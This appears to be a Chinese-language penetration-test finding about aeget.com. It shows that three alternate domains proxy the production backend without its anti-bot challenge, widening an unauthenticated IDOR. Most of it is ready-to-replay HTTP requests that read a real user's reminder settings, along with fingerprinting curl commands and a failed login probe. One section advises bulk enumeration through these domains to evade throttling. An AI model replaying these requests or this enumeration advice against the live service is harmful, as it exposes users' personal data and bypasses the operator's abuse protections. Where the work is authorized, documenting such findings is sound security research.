# AEGET「备用前端」= 同一生产后端反代入口（无边缘反爬）→ IDOR 面新入口

## 结论
三台被当作「备用前端」的域并非独立环境，而是 aeget.com 同一生产后端的反代入口，
且不在主站 edge 的 fl_js_validator_269 反爬之后：

| 域 | 边缘 | 备注 |
|---|---|---|
| ae260915app.cfd | Cloudflare | 无 fl_js 挑战 |
| ae-d-0913.xn--fhq220bjva769adubvwvw3eptfj6bfz7edjai14i.com | 阿里云 CDN | 无 fl_js 挑战 |
| ae-e.xn--fjq65jdt3e4ob.xn--fiqs8s | 阿里云 ESA（Server: ESA） | 无 fl_js 挑战 |

因此 main-site 上已证的 IDOR（见本库 aeget-futures-reminder-settings-idor-unauth）
获得 3 个无挑战、可高速枚举的入口，绕过主站的反爬节流。
账号门仍 fail-closed：/uc/p/login/first 返回 GeeTest 超时
{"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page"}，
/uc/u、/pro/u 无 token 均 403 —— 本入口是数据面扩大，不是账号接管。

## 前置条件
- 三域公网可达（分别走 Cloudflare / 阿里云 CDN / 阿里云 ESA）
- 不需要任何 Cookie / Authorization / token / sign
- 只需业务头 platform（web 或 ANDROID 均可）

## 复现请求（逐条）
### 1. 无鉴权读取真实生产用户 userId=1（核心 PoC）
```
GET /futures/fapi/market/v1/public/event/reminder/settings/user/1 HTTP/1.1
Host: ae260915app.cfd
User-Agent: <任意浏览器 UA>
platform: ANDROID
Accept: application/json
```
```
HTTP/2 200
application/json
{"code":0,"msg":"success","data":{"id":209,"tenantId":0,"userId":1,
 "openingReminderEnabled":true,"closingReminderEnabled":true,
 "openingReminderMinutes":99,"closingReminderMinutes":99,
 "createdTime":"2026-07-25T21:50:09","updatedTime":"2026-11-01T17:58:56"}}
```

### 2. 第二台备用前端（同后端同缺陷）
```
GET /futures/fapi/market/v1/public/event/reminder/settings/user/1 HTTP/1.1
Host: ae-d-0913.xn--fhq220bjva769adubvwvw3eptfj6bfz7edjai14i.com
```
→ 200，data.id=209、updatedTime=2026-11-01T17:58:56，与上一步逐字节相同。

### 3. 第三台备用前端
```
GET /futures/fapi/market/v1/public/event/reminder/settings/user/1 HTTP/1.1
Host: ae-e.xn--fjq65jdt3e4ob.xn--fiqs8s
```
→ 200，同上（走阿里云 ESA，Server: ESA）。

### 4. 与主站对齐（判定同库）
```
GET /futures/fapi/market/v1/public/event/reminder/settings/user/1 HTTP/1.1
Host: aeget.com
```
→ 200，返回与三台备用域完全相同的 id=209 记录。

## 「同一生产后端」三指纹判定
```
# a) 配置指纹（本组均 3672B）
curl -sk https://<D>/pro/p/app/conf | sha256sum
#    → 3ddabd285a43e732…  与主站一致

# b) OpenAPI 规模指纹
curl -sk https://<D>/futures/fapi/market/v3/api-docs | jq '.paths|length'
#    → 48，与主站一致

# c) 同一 userId 的 reminder/settings 返回体逐字节 diff
```
任两条一致即可判同后端；只有前端静态资源一致不足以判定。

## 阴性对照（必须做）
```
GET /uc/u/user/infos        Host: <备用域>   → HTTP/2 403, Content-Length: 0
GET /pro/u/withdraw/list    Host: <备用域>   → 403 0B
GET /                      Host: <备用域>   → 548B nginx 404, sha256 d4651721…
GET /qzv9x                 Host: <备用域>   → 同一 548B 404（排除 SPA 兜底）
```
说明：备用域只放开了 public 前缀，认证面并未整体失效。

## 账号门（未突破，勿浪费时间）
```
POST /uc/p/login/first HTTP/1.1
Host: ae260915app.cfd
Content-Type: application/x-www-form-urlencoded

username=13900000001&telCountryCode=86&password=<RSA 公钥 A 加密串>
```
→ {"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page"}

## 影响与用法边界
- 数据面：任意 userId 的提醒配置（开关、提前分钟数、创建/更新时间）可读；写/删能力见
  aeget-futures-reminder-settings-idor-unauth（同一接口族在 public 前缀下无鉴权）。
- 批量枚举时优先用这 3 个域，避免主站 fl_js_validator 的挑战与节流。
- 写操作只用自建大号 userId（如 999999）自建自删，改完清理。
- 时间戳 updatedTime 可用于判断账号活跃，属个人信息面，导出时脱敏。

## 产物
/opt/artex/data/tasks/1/i188/clone_fronts/（03_paths.txt、09_baseline.txt、auth_probe.log）
